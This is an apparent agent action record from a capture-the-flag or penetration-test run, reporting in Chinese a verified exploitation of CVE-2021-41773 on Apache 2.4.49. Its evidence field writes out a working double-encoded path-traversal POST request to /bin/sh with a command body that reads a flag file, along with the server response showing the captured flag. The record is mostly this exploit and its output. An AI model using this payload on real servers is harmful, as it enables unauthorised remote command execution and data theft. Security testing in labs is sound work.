# Action Call Record

## Action

- Name: finish
- Human Readable Thought: 

## Params

```json
{"@action":"finish","evidence":"## CVE-2021-41773 RCE 验证成功\n\n- **漏洞**: Apache/2.4.49 CVE-2021-41773 路径穿越 + RCE\n- **Payload**: `POST /cgi-bin/.%%32%65/.%%32%65/.%%32%65/.%%32%65/bin/sh` + body `echo;cat /tmp/flag*`\n- **响应**: HTTP 200, body=`flag{522200b1-5603-4ffd-bbdd-0b6a1db6cb2c}`\n- **结论**: 通过双重编码路径穿越触发CGI执行，成功读取/tmp下flag文件；/icons/前缀返回403为权限限制非有效利用路径","identifier":"cve_2021_41773_rce_verified","next_movements":[{"id":"test_cgi_bin_rce_variant","op":"done"},{"id":"test_icons_traversal_flag_variants","op":"done"}]}
```

